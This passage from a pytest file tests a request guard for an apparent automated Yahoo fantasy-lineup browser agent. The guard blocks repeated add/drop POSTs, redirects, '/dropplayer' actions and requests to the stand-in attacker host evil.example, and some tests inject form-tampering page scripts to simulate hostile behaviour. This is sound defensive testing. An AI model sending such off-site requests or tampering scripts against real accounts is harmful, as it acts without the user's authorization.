    "iframe": "add/drop POST is not the top-frame document navigation",
    "keepalive": "POST is not a navigation",
    "beacon": "POST is not a navigation",
}


@pytest.mark.browser
@pytest.mark.parametrize("send", list(SENDS_FIRST))
def test_browser_only_the_forms_own_post_of_the_registered_pair_leaves(
    home, proxy, monkeypatch, send
):
    page = ADD_HTML.replace("</body>", f"<iframe src='{FRAME_URL}'></iframe></body>")
    stub = Stub(
        {
            ADD_URL: html(page),
            FRAME_URL: html(FRAME_HTML),
            ("POST", ADD_POST_URL): html("<p>done</p>"),
            VERIFY_URL: html(KEPT_HTML),
        },
        real=True,
    )
    monkeypatch.setattr(
        session_mod,
        "SUBMIT_JS",
        "async (selector) => {"
        + SENDS_FIRST[send]
        + " await new Promise((r) => setTimeout(r, 500));"
        " document.querySelector(selector).submit(); }",
    )
    blocks: list = []
    with open_add_session(stub, proxy, blocks) as session:
        result = submit(session)
    assert (result.saved, result.posts) == (True, 1)
    assert tls_posts() == ONE_POST and len(stub.posts) == 1
    # The script's own send was tried, and denied before it left.
    assert [b for b in blocks if b[0] == "POST"] == [("POST", ADD_POST_URL, DENIED_SEND[send])]


@pytest.mark.browser
def test_browser_a_post_of_another_pair_while_armed_never_leaves(home, proxy, monkeypatch):
    # The form changed under the session after its check: the guard still holds the
    # registered pair only.
    stub = Stub({ADD_URL: html(ADD_HTML), ("POST", ADD_POST_URL): html("<p>done</p>")}, real=True)
    monkeypatch.setattr(
        session_mod,
        "SUBMIT_JS",
        "(selector) => { const f = document.querySelector(selector);"
        " f.elements.namedItem('apid').value = '6703'; f.submit(); }",
    )
    blocks: list = []
    with open_add_session(stub, proxy, blocks) as session:
        result = submit(session)
    assert (result.saved, result.posts, stub.posts, tls_posts()) == (False, 0, [], [])
    assert "guard refused" in result.problem
    assert [b[:2] for b in blocks if b[0] == "POST"] == [("POST", ADD_POST_URL)]


@pytest.mark.browser
def test_browser_a_second_post_of_the_registered_pair_never_leaves(home, proxy):
    # Yahoo's answer to the POST sends the same pair again, from the top frame.
    again = FRAME_HTML.replace("</form>", "</form><script>document.forms[0].submit()</script>")
    stub = Stub(
        {
            ADD_URL: html(ADD_HTML),
            ("POST", ADD_POST_URL): html(again),
            VERIFY_URL: html(KEPT_HTML),
        },
        real=True,
    )
    blocks: list = []
    with open_add_session(stub, proxy, blocks) as session:
        # The answer's own navigation may stop the load: still one POST out.
        with suppress(AddDropUnconfirmed):
            submit(session)
        pump_until(session, lambda: any(b[0] == "POST" for b in blocks))
    assert tls_posts() == ONE_POST and len(stub.posts) == 1
    assert [b[:2] for b in blocks if b[0] == "POST"] == [("POST", ADD_POST_URL)]


@pytest.mark.browser
@pytest.mark.parametrize("status", [307, 308])
def test_a_redirect_that_would_send_the_add_drop_post_again_is_denied_before_it_leaves(
    home, proxy, status
):
    # C3 (PR #36): a real server answers the add/drop POST with a method-keeping
    # redirect. The hop guard stops the re-POST; the save is never sent again.
    target = f"{BASE}/nba/2902/5/elsewhere"
    stub = Stub(
        {
            ADD_URL: html(ADD_HTML),
            ("POST", ADD_POST_URL): (status, {"Location": target}, ""),
            ("POST", target): html("sent again"),
            VERIFY_URL: html(ROSTER_HTML),
        },
        real=True,
    )
    blocks: list = []
    alarms: list = []
    alerts: list = []
    with open_session(stub, proxy, blocks, account="roto", alarms=alarms, adds_mode="live") as (
        session
    ):
        session.set_own_teams(ROTO_OWN)
        result = submit(session, alerts=alerts)
    assert tls_posts() == ONE_POST
    assert [url for url, _, _ in stub.posts] == [ADD_POST_URL]
    assert ("POST", target, "redirect would send the POST again") in blocks
    assert alarms[blocks.index(("POST", target, "redirect would send the POST again"))]
    assert (result.saved, result.posts) == (False, 1)
    assert [k for k, _, _ in alerts] == ["guard:roto", NOT_SAVED_KEY]
    assert "not sent again" in alerts[0][2]


@pytest.mark.browser
def test_a_302_after_the_add_drop_post_to_a_page_the_guard_denies_never_leaves(home, proxy):
    target = f"{BASE}/nba/2902/5/dropplayer"
    stub = Stub(
        {
            ADD_URL: html(ADD_HTML),
            ("POST", ADD_POST_URL): redirect(target),
            target: html("dropped"),
            VERIFY_URL: html(ROSTER_HTML),
        },
        real=True,
    )
    blocks: list = []
    alarms: list = []
    alerts: list = []
    with open_session(stub, proxy, blocks, account="roto", alarms=alarms, adds_mode="live") as (
        session
    ):
        session.set_own_teams(ROTO_OWN)
        result = submit(session, alerts=alerts)
    assert f"GET {target}" not in stub.seen and tls_posts() == ONE_POST
    assert ("GET", target, "redirect: action pattern '/dropplayer'") in blocks
    assert alarms[blocks.index(("GET", target, "redirect: action pattern '/dropplayer'"))]
    assert (result.saved, result.posts) == (False, 1)
    assert [k for k, _, _ in alerts] == ["guard:roto", NOT_SAVED_KEY]


HINT = "Sec-CH-UA-Full-Version-List"


class HintStub(Stub):
    """Records whether each add page GET carried the client hint."""

    def answer(self, method, url, body, headers):
        if method == "GET" and "addplayer" in url:
            self.seen.append(f"hint={headers.get(HINT.lower()) is not None}")
        return super().answer(method, url, body, headers)


@pytest.mark.browser
def test_chromes_one_critical_ch_restart_of_the_armed_add_page_loads(home, proxy):
    # The probe for PR #36's Critical-CH note: Chrome sends the add page's GET again
    # under the same networkId, with the hint, and no redirectedRequestId. That one
    # restart is let on; the add page loads and the save goes through.
    hints = {"Accept-CH": HINT, "Critical-CH": HINT}
    stub = HintStub(
        {
            ADD_URL: (200, hints, ADD_HTML),
            ("POST", ADD_POST_URL): html("<p>done</p>"),
            VERIFY_URL: html(KEPT_HTML),
        },
        real=True,
    )
    blocks: list = []
    with open_add_session(stub, proxy, blocks) as session:
        result = submit(session)
    assert [s for s in stub.seen if "hint=" in s][:2] == ["hint=False", "hint=True"]
    assert [b for b in blocks if "addplayer" in b[1]] == []
    assert (result.saved, result.posts) == (True, 1)
    assert tls_posts() == ONE_POST


def test_each_request_the_guard_lets_out_is_reported_as_sent_and_no_other():
    sent, blocked = [], []
    session = BrowserSession(
        "roto", OWN, FAST, lambda *b: blocked.append(b[:2]), on_request=lambda *r: sent.append(r)
    )
    page = f"{BASE}/nba/51006/players"
    assert route_once(session, _FakeRequest(page)) == ["fallback"]
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == ["abort:blockedbyclient"]
    assert sent == [("GET", page)] and blocked == [("GET", ADD_PAGE_URL)]


def test_a_request_whose_handing_on_fails_is_not_reported_as_sent():
    sent = []
    session = BrowserSession("roto", OWN, FAST, on_request=lambda *r: sent.append(r))

    class Gone(_FakeRoute):
        def fallback(self) -> None:
            raise RuntimeError("the page is gone")

    session._on_route(Gone(), _FakeRequest(f"{BASE}/nba/51006/players"))
    assert sent == []


def test_a_broken_request_observer_never_stops_a_request():
    def broken(method, url):
        raise ValueError("log full")

    session = BrowserSession("roto", OWN, FAST, on_request=broken)
    assert route_once(session, _FakeRequest(f"{BASE}/nba/51006/players")) == ["fallback"]
    assert route_once(BrowserSession("roto", OWN, FAST), _FakeRequest(f"{BASE}/nba/51006")) == [
        "fallback"
    ]


PRELOADING_OFF = {"disabledByPreference": True, "disabledByDataSaver": False}


@dataclass
class _FakeCdp:
    """A CDP session: records each command; those in ``broken`` raise. ``preload``
    is the state Chrome reports as the Preload domain is enabled (None: none)."""

    sent: list = field(default_factory=list)
    broken: frozenset = frozenset()
    handlers: dict = field(default_factory=dict)
    log: list = field(default_factory=list)
    preload: dict | None = field(default_factory=lambda: dict(PRELOADING_OFF))
    prefix: str = ""

    def send(self, method: str, params: dict | None = None) -> dict:
        self.sent.append((method, params))
        self.log.append(self.prefix + method)
        if method in self.broken:
            raise RuntimeError("target closed")
        if method == "Page.getFrameTree":
            return {"frameTree": {"frame": {"id": "MAIN"}}}
        if method == "Preload.enable" and self.preload is not None:
            self.handlers["Preload.preloadEnabledStateUpdated"](self.preload)
        return {}

    def on(self, event: str, handler) -> None:
        self.handlers[event] = handler

    @property
    def methods(self) -> list[str]:
        return [method for method, _ in self.sent]


class _FakeChrome:
    """What sync_playwright() starts, down to one page: records Chrome's launch
    options and, in ``log``, the order of the hop guard and the first navigation."""

    def __init__(self, cdp: _FakeCdp) -> None:
        self.options: dict = {}
        self.cdp = cdp
        log = cdp.log
        self.browser_cdp = _FakeCdp(log=log, prefix="browser ")
        # What the startup check finds still reachable on the first page.
        self.present: object = []

        def evaluate(script: str) -> object:
            log.append("evaluate" if script == session_mod.PRESENT_APIS_JS else script)
            return self.present

        page = SimpleNamespace(
            goto=lambda url: log.append(f"goto {url}"),
            on=lambda *a: None,
            close=lambda: None,
            evaluate=evaluate,
        )

        def route(pattern: str, handler) -> None:
            if handler is session_mod._answer_check:
                log.append(f"route {pattern} to the check")

        def unroute(pattern: str, handler) -> None:
            assert handler is session_mod._answer_check
            log.append(f"unroute {pattern}")

        self.context = SimpleNamespace(
            add_init_script=lambda js: None,
            route=route,
            unroute=unroute,
            route_web_socket=lambda *a: None,
            pages=[page],
            new_cdp_session=lambda p: cdp if p is page else None,
            browser=SimpleNamespace(
                new_browser_cdp_session=lambda: self.browser_cdp, version="158.0.8127.108"
            ),
            on=lambda *a: None,
            close=lambda: log.append("close"),
        )

    def launch(self, profile, **options):
        self.options = options
        return self.context

    def start(self):
        chromium = SimpleNamespace(launch_persistent_context=self.launch)
        return SimpleNamespace(chromium=chromium, stop=lambda: None)


def navigations(chrome: _FakeChrome) -> list[str]:
    """Every page the session loaded but the startup check's, which is answered locally."""
    check = f"goto {session_mod.STARTUP_CHECK_URL}"
    return [step for step in chrome.cdp.log if step.startswith("goto") and step != check]


def fake_chrome(monkeypatch, cdp: _FakeCdp | None = None) -> _FakeChrome:
    chrome = _FakeChrome(cdp or _FakeCdp())
    monkeypatch.setattr(session_mod, "sync_playwright", lambda: chrome)
    return chrome


def test_chrome_checks_certificates_and_uses_no_proxy_unless_a_test_says_so(home, monkeypatch):
    monkeypatch.setenv("LINEUPS_AGENT_CHROME", "/chrome")
    chrome = fake_chrome(monkeypatch)
    with BrowserSession("h2h", OWN, FAST):
        pass
    # HTTP/1.1 only: Chrome acts on a 103 Early Hints over HTTP/2 or HTTP/3, unseen; and
    # not over HTTP/1.1 either, whatever a variations seed says. Playwright's own
    # --disable-features is passed back with that feature added.
    playwrights, merged = session_mod.disable_features_args(["EnableEarlyHintsOnHttp11"])
    assert chrome.options == {
        "executable_path": "/chrome",
        "headless": True,
        "service_workers": "block",
        "ignore_default_args": ["--use-mock-keychain", playwrights],
        "args": ["--disable-http2", "--disable-quic", merged],
    }
    proxy = {"server": "http://127.0.0.1:1"}
    seams = fake_chrome(monkeypatch)
    with BrowserSession("h2h", OWN, FAST, proxy=proxy, ignore_https_errors=True):
        pass
    # Playwright's setting misses a cross-site frame's network partition; the flag doesn't.
    assert seams.options == {
        **chrome.options,
        "proxy": proxy,
        "ignore_https_errors": True,
        "args": ["--disable-http2", "--disable-quic", merged, "--ignore-certificate-errors"],
    }


def test_disable_features_args_name_each_feature_once():
    own, merged = session_mod.disable_features_args(["MediaRouter", "Extra", "Extra"])
    playwrights = list(session_mod.PLAYWRIGHT_DISABLED_FEATURES)
    assert own == "--disable-features=" + ",".join(playwrights)
    assert merged == "--disable-features=" + ",".join([*playwrights, "Extra"])


class _CountingPlaywright:
    """sync_playwright() that counts the Playwrights started and stopped, gives each
    profile's launch its own fake Chrome (``chromes``, by profile name), fails to
    launch on the profiles in ``failing`` and, when told, to close a Chrome or stop."""

    def __init__(self) -> None:
        self.starts = self.stops = 0
        self.chromes: dict[str, _FakeChrome] = {}
        self.failing: set[str] = set()
        self.stop_fails = False
        self.close_fails = False

    @property
    def running(self) -> int:
        return self.starts - self.stops

    def launch(self, profile, **options):
        name = Path(profile).name
        if name in self.failing:
            raise PlaywrightError(f"{name}: Chrome did not start")
        self.chromes[name] = chrome = _FakeChrome(_FakeCdp())
        if self.close_fails:
            chrome.context.close = self._fail_to_close
        return chrome.launch(profile, **options)

    @staticmethod
    def _fail_to_close() -> None:
        raise PlaywrightError("Chrome did not close")

    def stop(self) -> None:
        self.stops += 1
        if self.stop_fails:
            raise PlaywrightError("Playwright did not stop")

    def start(self):
        self.starts += 1
        chromium = SimpleNamespace(launch_persistent_context=self.launch)
        return SimpleNamespace(chromium=chromium, stop=self.stop)


@pytest.fixture
def counting(home, monkeypatch) -> _CountingPlaywright:
    playwright = _CountingPlaywright()
    monkeypatch.setattr(session_mod, "sync_playwright", lambda: playwright)
    return playwright


def test_a_lone_session_starts_its_own_playwright_and_stops_it_on_close(counting):
    with BrowserSession("h2h", OWN, FAST):
        assert (counting.starts, counting.stops) == (1, 0)
    assert (counting.starts, counting.stops) == (1, 1)
    with BrowserSession("h2h", OWN, FAST):
        assert counting.running == 1  # the next session on the thread starts a new one
    assert (counting.starts, counting.stops) == (2, 2)


def test_a_session_nested_on_the_thread_takes_its_running_playwright(counting):
    """A second sync Playwright on a thread whose first still runs fails ("using
    Playwright Sync API inside the asyncio loop"): the bbm session opened inside the
    roto one takes the thread's running Playwright, with its own Chrome and profile."""
    with BrowserSession("roto", OWN, FAST):
        with bbm_session():
            assert (counting.starts, counting.stops) == (1, 0)
            assert set(counting.chromes) == {"roto", "bbm"}
            assert counting.chromes["roto"].context is not counting.chromes["bbm"].context
        # The inner one closed its own Chrome only, and left Playwright running.
        assert counting.chromes["bbm"].cdp.log[-1] == "close"
        assert "close" not in counting.chromes["roto"].cdp.log
        assert counting.running == 1
        with bbm_session():  # the outer session's Playwright still serves the thread
            assert counting.starts == 1
        assert counting.running == 1
    assert (counting.starts, counting.stops) == (1, 1)  # the last one out stops it


def test_a_failure_inside_a_nested_sessions_enter_leaves_the_outer_one_working(counting):
    counting.failing.add("bbm")
    with BrowserSession("roto", OWN, FAST):
        with pytest.raises(PlaywrightError, match="bbm"):
            bbm_session().__enter__()
        assert (counting.starts, counting.stops) == (1, 0)
        assert not profile_locked(paths.profile_dir("bbm"))  # its lock went too
        counting.failing.clear()
        with bbm_session():
            assert counting.starts == 1  # still the outer session's Playwright
    assert counting.running == 0


def test_a_failure_inside_a_lone_sessions_enter_stops_its_playwright(counting):
    counting.failing.add("h2h")
    with pytest.raises(PlaywrightError, match="h2h"):
        BrowserSession("h2h", OWN, FAST).__enter__()
    assert (counting.starts, counting.stops) == (1, 1)
    with BrowserSession("roto", OWN, FAST):
        assert counting.starts == 2  # nothing of the failed one is reused


def test_a_session_on_another_thread_starts_that_threads_own_playwright(counting):
    seen: list[int] = []

    def other_thread() -> None:
        with bbm_session():
            seen.append(counting.starts)

    with BrowserSession("roto", OWN, FAST):
        thread = threading.Thread(target=other_thread)
        thread.start()
        thread.join()
        assert seen == [2] and counting.running == 1
    assert (counting.starts, counting.stops) == (2, 2)


def test_a_chrome_that_fails_to_close_still_stops_the_threads_playwright(counting):
    counting.close_fails = True
    with pytest.raises(PlaywrightError, match="close"), BrowserSession("h2h", OWN, FAST):
        pass
    assert (counting.starts, counting.stops) == (1, 1)


def test_a_playwright_that_fails_to_stop_is_never_handed_to_the_next_session(counting):
    counting.stop_fails = True
    with pytest.raises(PlaywrightError, match="stop"), BrowserSession("h2h", OWN, FAST):
        pass
    counting.stop_fails = False
    with BrowserSession("h2h", OWN, FAST):
        assert counting.starts == 2  # a new one, not the one that failed to stop


def profile_locked(profile: Path) -> bool:
    try:
        with ProfileLock(profile):
            return False
    except BrowserBusy:
        return True


def chrome_recording_argv(folder: Path) -> tuple[Path, Path]:
    """A stand-in Chrome that writes the arguments it was started with to a file and exits,
    so a launch fails right after: (the executable, that file)."""
    argv = folder / "argv.txt"
    chrome = folder / "chrome"
    chrome.write_text(f"#!/bin/sh\nprintf '%s\\n' \"$@\" > {shlex.quote(str(argv))}\nexit 1\n")
    chrome.chmod(0o755)
    return chrome, argv


def disabled_features(argv: Path) -> list[list[str]]:
    """Each --disable-features argument Chrome got, as its list of features."""
    prefix = "--disable-features="
    lines = argv.read_text().splitlines()
    return [line.removeprefix(prefix).split(",") for line in lines if line.startswith(prefix)]


def test_the_session_keeps_every_feature_playwright_turns_off_and_adds_its_own(
    home, tmp_path, monkeypatch
):
    # Chrome reads only the last --disable-features: a second one would turn Playwright's
    # features (no network-time or search preconnects, no CORS-redirect restarts) back on.
    chrome, argv = chrome_recording_argv(tmp_path)
    with real_sync_playwright() as playwright, suppress(PlaywrightError):
        playwright.chromium.launch_persistent_context(
            str(tmp_path / "plain"), executable_path=str(chrome), headless=True
        )
    (playwrights,) = disabled_features(argv)  # what the installed Playwright passes
    monkeypatch.setenv(session_mod.CHROME_ENV, str(chrome))
    with pytest.raises(PlaywrightError):
        BrowserSession("h2h", OWN, FAST).__enter__()
    (features,) = disabled_features(argv)  # one, and every one of Playwright's is in it
    assert features == [*playwrights, "EnableEarlyHintsOnHttp11"]


def launch_reading_profile(chrome: _FakeChrome, profile: Path) -> dict:
    """What the profile holds as Chrome starts: its Preferences, Local State and files."""
    seen: dict = {}
    launch = chrome.launch

    def reading(where, **options):
        seen["files"] = sorted(p.name for p in profile.iterdir())
        seen["prefs"] = json.loads((profile / "Default" / "Preferences").read_text())
        seen["local_state"] = json.loads((profile / "Local State").read_text())
        return launch(where, **options)

    chrome.launch = reading
    return seen


def test_a_session_starts_chrome_with_no_stored_variations_seed(home, monkeypatch):
    profile = paths.profile_dir("h2h")
    profile.mkdir(parents=True)
    for name in ("VariationsSeedV2", "VariationsSafeSeedV2", "Variations"):
        (profile / name).write_bytes(b"seed")
    (profile / "Local State").write_text(json.dumps({"variations_seed_date": 1, "keep": 2}))
    seen = launch_reading_profile(fake_chrome(monkeypatch), profile)
    with BrowserSession("h2h", OWN, FAST):
        pass
    assert seen["files"] == [".lineups.lock", "Default", "Local State"]
    assert seen["local_state"] == {"keep": 2}


def test_safe_browsing_is_on_in_the_login_window_and_off_again_in_the_next_session(
    chrome_env, monkeypatch
):
    assert login_mod.login("roto", stdin_is_tty=True, read_line=lambda _: None) == 0
    profile = paths.profile_dir("roto")
    login_prefs = json.loads((profile / "Default" / "Preferences").read_text())
    assert login_prefs["safebrowsing"]["enabled"] is True
    (profile / "Local State").write_text("{}")
    seen = launch_reading_profile(fake_chrome(monkeypatch), profile)
    with BrowserSession("roto", OWN, FAST):
        pass
    assert seen["prefs"]["safebrowsing"]["enabled"] is False
    assert seen["prefs"]["autofill"] == login_prefs["autofill"]


EVERY_REQUEST = {"patterns": [{"urlPattern": "*", "requestStage": "Request"}]}


def test_the_hop_guard_pauses_every_request_before_the_first_navigation(home, monkeypatch):
    chrome = fake_chrome(monkeypatch)
    with BrowserSession("h2h", OWN, FAST):
        pass
    # Preloading is asked about before any page loads; then only the startup check's
    # page, answered locally, comes before the hop guard.
    assert chrome.cdp.log == [
        "Preload.enable",
        "Preload.disable",
        "route **/* to the check",
        "goto https://lineups-agent.invalid/",
        "evaluate",
        "unroute **/*",
        "Page.getFrameTree",
        "Fetch.enable",
        "Target.setAutoAttach",
        "browser Fetch.enable",
        "goto about:blank",
        "close",
    ]
    assert ("Fetch.enable", EVERY_REQUEST) in chrome.cdp.sent
    assert "Fetch.requestPaused" in chrome.cdp.handlers


def test_the_hop_guard_holds_each_target_under_the_page_and_requests_that_outlive_one(
    home, monkeypatch
):
    chrome = fake_chrome(monkeypatch)
    with BrowserSession("h2h", OWN, FAST):
        pass
    # Each child target (a cross-process frame, a worker) is held until it is
    # guarded; not flattened, so its messages reach this session wrapped.
    assert (
        "Target.setAutoAttach",
        {"autoAttach": True, "waitForDebuggerOnStart": True, "flatten": False},
    ) in chrome.cdp.sent
    for event in (
        "Target.attachedToTarget",
        "Target.receivedMessageFromTarget",
        "Target.detachedFromTarget",
    ):
        assert event in chrome.cdp.handlers
    assert chrome.browser_cdp.sent == [("Fetch.enable", EVERY_REQUEST)]
    assert "Fetch.requestPaused" in chrome.browser_cdp.handlers


@pytest.mark.parametrize(
    "state",
    [None, {**PRELOADING_OFF, "disabledByPreference": False}, {}, {"disabledByPreference": 1}],
    ids=["no-report", "preloading-on", "no-field", "not-true"],
)
def test_a_session_starts_only_once_chrome_says_preloading_is_off(home, monkeypatch, state):
    # Speculation-rules prefetch and prerender pass every guard: a setting Chrome
    # ignored (renamed, say) is no session, never preloading nothing judges.
    chrome = fake_chrome(monkeypatch, _FakeCdp(preload=state))
    with pytest.raises(PreloadingOn) as raised:
        BrowserSession("h2h", OWN, FAST).__enter__()
    # The crash alert carries this: what is wrong, what it costs, what to do.
    message = str(raised.value)
    for words in ("'Preload pages'", "net.network_prediction_options", "h2h profile"):
        assert words in message
    assert "lineups are not being set" in message and "Report this" in message
    # Refused before any page loads, the check's own included: with preloading on,
    # Chrome would look up and preconnect to its host.
    assert chrome.cdp.log == ["Preload.enable", "Preload.disable", "close"]
    with ProfileLock(paths.profile_dir("h2h")):
        pass


def test_a_session_starts_only_once_its_first_page_reaches_no_unguarded_api(home, monkeypatch):
    chrome = fake_chrome(monkeypatch)
    chrome.present = ["WebTransport", "navigator.runAdAuction"]
    versions: list[str] = []
    with pytest.raises(UnguardedApisPresent) as raised:
        BrowserSession("roto", OWN, FAST, on_chrome=versions.append).__enter__()
    assert raised.value.present == ["WebTransport", "navigator.runAdAuction"]
    # The new Chrome is still recorded: status shows the version every session refuses on.
    assert versions == ["158.0.8127.108"]
    # The crash alert carries this: the names first (the alert keeps 300 characters),
    # what it costs and what to do.
    message = str(raised.value)
    assert message.startswith(
        "Page scripts in the roto profile's Chrome can reach WebTransport, navigator.runAdAuction, "
    )
    assert "lineups are not being set" in message and "Report this" in message
    # Refused before the hop guard and the first page that could reach anything.
    assert chrome.cdp.log == [
        "Preload.enable",
        "Preload.disable",
        "route **/* to the check",
        "goto https://lineups-agent.invalid/",
        "evaluate",
        "close",
    ]
    with ProfileLock(paths.profile_dir("roto")):
        pass


@pytest.mark.parametrize("answer", [None, {}, "", 0])
def test_a_startup_check_that_gives_no_list_starts_no_session(home, monkeypatch, answer):
    chrome = fake_chrome(monkeypatch)
    chrome.present = answer
    with pytest.raises(UnguardedApisPresent) as raised:
        BrowserSession("h2h", OWN, FAST).__enter__()
    assert raised.value.present == ["(the check page gave no list)"]
    assert navigations(chrome) == []


def test_the_startup_checks_route_answers_its_page_and_refuses_everything_else():
    def answered(url: str) -> list:
        calls: list = []
        route = SimpleNamespace(
            request=_FakeRequest(url),
            fulfill=lambda **response: calls.append(response),
            abort=lambda reason: calls.append(f"abort:{reason}"),
        )
        session_mod._answer_check(route)
        return calls

    assert answered("https://lineups-agent.invalid/") == [
        {
            "status": 200,
            "content_type": "text/html",
            "body": "<!doctype html><title>startup check</title>",
        }
    ]
    others = (
        "https://lineups-agent.invalid/x",
        f"{BASE}/nba/51006/9",
        "http://lineups-agent.invalid/",
    )
    for url in others:
        assert answered(url) == ["abort:blockedbyclient"]


def test_the_startup_check_reads_every_removed_api_and_every_absent_one():
    script = session_mod.PRESENT_APIS_JS
    names = [*session_mod.UNGUARDED_APIS, *session_mod.ABSENT_APIS]
    properties = [*session_mod.UNGUARDED_PROPERTIES, *session_mod.ABSENT_PROPERTIES]
    for name in names:
        assert json.dumps([name, [], name]) in script
    for holder, name in properties:
        assert json.dumps([f"{holder}.{name}", holder.split("."), name]) in script
    assert session_mod.ABSENT_APIS == ("sharedStorage",)
    assert session_mod.ABSENT_PROPERTIES == (
        ("navigator", "runAdAuction"),
        ("navigator", "joinAdInterestGroup"),
    )


def test_each_session_tells_on_chrome_its_version_and_a_broken_one_never_stops_it(
    home, monkeypatch
):
    fake_chrome(monkeypatch)
    versions: list[str] = []
    with BrowserSession("h2h", OWN, FAST, on_chrome=versions.append):
        pass
    assert versions == ["158.0.8127.108"]

    def broken(version: str) -> None:
        raise ValueError("state locked")

    chrome = fake_chrome(monkeypatch)
    with BrowserSession("h2h", OWN, FAST, on_chrome=broken):
        pass
    assert "evaluate" in chrome.cdp.log  # it started all the same
    with BrowserSession("h2h", OWN, FAST):  # no observer: nothing asked
        pass


def test_a_session_whose_hop_guard_cannot_start_never_navigates(home, monkeypatch):
    chrome = fake_chrome(monkeypatch, _FakeCdp(broken=frozenset({"Fetch.enable"})))
    with pytest.raises(RuntimeError, match="target closed"):
        BrowserSession("h2h", OWN, FAST).__enter__()
    assert navigations(chrome) == []
    assert chrome.cdp.log[-1] == "close"  # Chrome is shut and the profile freed
    with ProfileLock(paths.profile_dir("h2h")):
        pass


def paused(
    url: str,
    method: str = "GET",
    *,
    hop: bool = True,
    kind: str = "Document",
    frame="MAIN",
    network_id=None,
) -> dict:
    event = {
        "requestId": "r2",
        "request": {"method": method, "url": url},
        "resourceType": kind,
        "frameId": frame,
    }
    if network_id is not None:
        event["networkId"] = network_id
    if hop:
        event["redirectedRequestId"] = "r1"
    return event


def pause(event: dict, cdp: _FakeCdp | None = None, session=None) -> tuple[list, list, list]:
    """Hand ``event`` to the hop guard: (CDP commands, sent, blocked)."""
    cdp = cdp or _FakeCdp()
    session = session or BrowserSession("h2h", OWN, FAST)
    sent, blocked = [], []
    session._on_request = lambda *r: sent.append(r)
    session._on_block = lambda *b: blocked.append(b)
    session._on_paused(cdp, "MAIN", event)
    return cdp.methods, sent, blocked


CONTINUE = "Fetch.continueRequest"
FAIL = "Fetch.failRequest"


LINEUP_BODY = urlencode([*HIDDEN_FIELDS, ("6057", "Util"), ("5294", "C")])
FORM = {"Content-Type": "application/x-www-form-urlencoded"}
PREFLIGHT = {"access-control-request-method": "GET", "Origin": BASE}


def first_request(
    url: str, method: str = "GET", *, body=None, entries=None, headers=None, **kw
) -> dict:
    """A first request, as Chrome pauses it: a networkId of its own."""
    event = paused(url, method, hop=False, network_id=kw.pop("network_id", "n1"), **kw)
    request = event["request"]
    if body is not None:
        request["postData"] = body
    if entries is not None:
        request["postDataEntries"] = [
            {"bytes": base64.b64encode(part.encode()).decode()} for part in entries
        ]
    if headers is not None:
        request["headers"] = headers
    return event


@pytest.mark.parametrize(
    "event",
    [
        first_request(TEAM_URL),
        first_request(SAVE_URL, "POST", entries=[LINEUP_BODY[:20], LINEUP_BODY[20:]], headers=FORM),
        first_request(SAVE_URL, "POST", body=LINEUP_BODY, headers=FORM),
        first_request(YIMG_URL, "OPTIONS", kind="XHR", headers=PREFLIGHT),
    ],
    ids=["read", "lineup-save", "lineup-save-postData", "cors-preflight"],
)
def test_a_first_request_the_guard_allows_goes_on_for_the_route_hook_to_judge_and_log(event):
    cdp = _FakeCdp()
    assert pause(event, cdp) == ([CONTINUE], [], [])
    assert cdp.sent == [(CONTINUE, {"requestId": "r2"})]


@pytest.mark.parametrize(
    ("event", "reason", "alarming"),
    [
        (first_request(f"{EVIL}/x", "POST", kind="Fetch"), "foreign host evil.example", False),
        (first_request(f"{EVIL}/x"), "foreign host evil.example", True),
        (first_request(f"{EVIL}/x", "OPTIONS", kind="Fetch"), "foreign host evil.example", False),
        (
            first_request(f"{EVIL}/x", "OPTIONS", kind="XHR", headers=PREFLIGHT),
            "preflight: foreign host evil.example",
            False,
        ),
        (
            first_request(DROP_URL, "OPTIONS", kind="XHR", headers=PREFLIGHT),
            "preflight: action pattern '/dropplayer'",
            True,
        ),
        (
            first_request(f"{BASE}/nba/51006/9/x", "OPTIONS", kind="Fetch"),
            "method OPTIONS not allowed",
            True,
        ),
        (
            first_request(SAVE_URL, "POST", body="crumb=X", headers=FORM),
            "lineup POST date missing or not YYYY-MM-DD",
            True,
        ),
        (
            first_request(SAVE_URL, "POST", body=LINEUP_BODY, kind="Fetch", headers=FORM),
            "POST is not a navigation",
            True,
        ),
    ],
    ids=[
        "post-off-yahoo",
        "page-off-yahoo",
        "options",
        "preflight-off-yahoo",
        "preflight-action",
        "options-fantasy",
        "bad-body",
        "by-script",
    ],
)
def test_a_first_request_the_guard_denies_is_failed_here_too(event, reason, alarming):
    # Playwright continues a request it can't tie to a frame without routing it, so
    # the route hook may never see it.
    cdp = _FakeCdp()
    methods, sent, blocked = pause(event, cdp)
    assert methods == [FAIL] and sent == []
    request = event["request"]
    [(method, url, why, alarmed)] = blocked
    assert (method, url, alarmed) == (request["method"], request["url"], alarming)
    assert why == reason


def test_a_first_request_gets_the_route_hooks_grants_but_leaves_disarming_to_it():
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = ADD_PAGE_URL
    assert pause(first_request(ADD_PAGE_URL), session=session) == ([CONTINUE], [], [])
    assert session._armed_add_page == ADD_PAGE_URL
    other = BrowserSession("h2h", OWN, FAST)
    other._armed_add_page = ADD_PAGE_URL
    assert pause(first_request(ADD_PAGE_URL), session=other)[0] == [FAIL]


def test_a_first_request_gets_the_add_page_grant_only_for_the_top_frame():
    # The grant needs the page itself: the same URL loading in an iframe is denied.
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = ADD_PAGE_URL
    methods, sent, blocked = pause(first_request(ADD_PAGE_URL, frame="IFRAME"), session=session)
    assert methods == [FAIL] and sent == []
    assert [b[0:2] for b in blocked] == [("GET", ADD_PAGE_URL)]
    assert session._armed_add_page == ADD_PAGE_URL


def test_a_first_request_to_a_login_page_reads_as_needs_login():
    session = BrowserSession("h2h", OWN, FAST)
    url = "https://login.yahoo.com/?done=x"
    assert pause(first_request(url), session=session)[2] == [("GET", url, "login page", False)]
    assert session._saw_login_navigation


@pytest.mark.parametrize(
    ("method", "url", "reason", "alarming"),
    [
        ("POST", DROP_URL, "unrouted POST (a keepalive fetch or beacon)", True),
        ("POST", SAVE_URL, "unrouted POST (a keepalive fetch or beacon)", True),
        ("GET", DROP_URL, "unrouted: action pattern '/dropplayer'", True),
        ("GET", f"{EVIL}/x", "unrouted: foreign host evil.example", False),
        ("GET", "https://login.yahoo.com/?done=x", "unrouted: login page", False),
        ("OPTIONS", f"{EVIL}/x", "unrouted OPTIONS (a keepalive fetch or beacon)", False),
    ],
)
def test_a_request_without_network_id_is_judged_here_since_no_route_sees_it(
    method, url, reason, alarming
):
